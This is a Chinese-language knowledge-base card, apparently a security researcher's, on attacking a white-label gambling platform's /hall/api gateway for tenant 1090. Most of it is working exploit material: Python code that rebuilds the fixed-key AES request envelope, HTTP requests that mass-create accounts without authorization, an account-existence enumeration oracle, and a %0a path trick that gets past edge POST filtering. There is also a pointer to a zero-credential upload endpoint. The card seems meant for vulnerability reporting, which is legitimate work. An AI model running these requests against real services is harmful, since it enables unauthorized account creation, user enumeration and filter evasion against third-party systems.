# WG-lobby 白标盘 siteCode=1090 匿名批量铸号 + 账号存在性 oracle

> 本条是 kb#786（batchCreateAccount 通用条目）的 **1090 租户判型卡**，与 kb#800（3316 户）同类。
> 所有用户名/密码/token 均为本次自建的测试值。

## 0. 适用面

- WG-lobby 系白标资金盘（/hall/api 网关、siteCode 白标、rolldown/Vite 前端、AES-128-CBC 固定 k1 信封）
- 本例前端为 CloudFront 落地域，siteCode=1090 / currency=CNY
- 同一后端还托管 siteCode=978 等租户，便于做权限差异对照

## 1. 前置

- `/hall/api` 前缀可达
- 本机有系统代理时必须 `curl --noproxy '*'` / `requests trust_env=False`
- 无需账号 / Cookie / 验证码
- 头：`siteCode`、`currency`、`x-version: 9`、`x-data-mode: chipher`、`Content-Type: text/plain`
- `token` 填匿名 `getSysInfo` 返回的公开 staticToken（平台级共享，不是用户凭据）

## 2. 匿名取 staticToken

```http
GET /hall/api/gohal/getSysInfo?os_type=4 HTTP/1.1
Host: <HOST>
siteCode: 1090
currency: CNY
x-version: 9
```

```json
{"code":1,"data":{"token":"<STATIC_TOKEN>","registermode":3}}
```

## 3. 信封算法

```python
import hashlib, base64, json, time
from Crypto.Cipher import AES

def k1_of(token: str) -> str:
    return hashlib.md5((token + hashlib.md5(token.encode()).hexdigest()).encode()).hexdigest()[2:18]

def seal(token: str, obj: dict) -> str:
    raw = json.dumps(obj, separators=(',', ':')).encode()
    pad = 16 - len(raw) % 16
    raw += b'\x00' * pad                      # zeroPad
    c = AES.new(k1_of(token).encode(), AES.MODE_CBC, b'5421698523412578')
    return base64.b64encode(c.encrypt(raw)).decode()
```

## 4. 匿名批量铸号

```http
POST /hall/api/agent/promote/batchCreateAccount HTTP/1.1
Host: <HOST>
siteCode: 1090
currency: CNY
x-version: 9
x-data-mode: chipher
Content-Type: text/plain
token: <STATIC_TOKEN>

<base64(AES({"accountType":2,"list":[{"username":"zz1090a7819","password":"Aa123456!"}],"time":<epoch>}))>
```

回显：

```json
{"code":1,"msg":"返回成功","data":{"succeedList":[{"username":"zz1090a7819","password":"Aa123456!"}],"failedList":null}}
```

第二次（`zzcmp10907859`）与 `accountType=5`（`zzag8022`）同样进入 `succeedList`。

## 5. 独立存在性复核（同时是账号枚举 oracle）

```http
POST /hall/api/agent/promote/checkBatchCreateAccount
（同一信封）
{"accountType":2,"list":[
  {"username":"zz1090a7819","password":"Aa123456!"},
  {"username":"zzcmp10907859","password":"Aa123456!"},
  {"username":"zznew8018","password":"Aa123456!"}
]}
```

```json
{"code":1,"msg":"返回成功","data":{"list":["zz1090a7819","zzcmp10907859"]}}
```

未建名 `zznew8018` 不返回 → 账号真实落库；该接口本身即可匿名批量判定账号是否存在。

## 6. 租户差异定位（必做）

同一请求体改 `siteCode: 978`：

```json
{"errorCode":41060,"code":0,"msg":"没有此类型账号开户权限"}
```

说明 1090 的成立源于 **该租户缺失开户权限校验**，不是信封/参数错。上报时写清是租户级配置差异。

## 7. 登录侧边界（避免夸大）

```http
POST /hall/api/member/login%0a
```

- 存在账号 / 错误口令 / 不存在账号 → **均返回** `{"code":1125,"errorCode":41001125,"msg":"<md5>"}`
- `1125` 是账号校验之前的人机验证门（点选），因此铸出的账号无法直接换 member 会话
- 该 1125 不区分账号真伪，不能当存在性 oracle

用 guest 会话（account_type=1）回打 promote/finance 写口（createAccountV2/transfer/claim/childLoan）被「参数异常/试玩账号无权限」拒绝。

## 8. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 403 / 13B `403 forbidden` | 边缘「POST+敏感路径」规则 | 路径尾加 `%0a`（见 kb#636） |
| `410099` | 设备态/币种头不对 | 补齐 `currency`（该户启用币种）与 `x-version` |
| `41060` | 该租户无开户权限 | 换租户；1090 成立不代表全平台 |
| 200 code=0 | 参数/权限问题 | 看 msg 区分，不要一律当未授权 |
| 假 200 HTML | 代理未绕过 | `--noproxy '*'` / `trust_env=False` |

## 9. 与其它条目的关系

- **kb#786**：batchCreateAccount 通用手法（132/1695/323x 租户）。本条是 1090 租户判型 + 新增 `checkBatchCreateAccount` 存在性 oracle 与 978 的 41060 负控。
- **kb#800**：3316 户同类判型卡（登录门 1125）。
- **kb#636**：路径尾 `%0a` 绕边缘 POST 规则。
- **kb#1283**：同 host 的 `/hall/api/backstage/upload` 零凭据上传（978/1090）。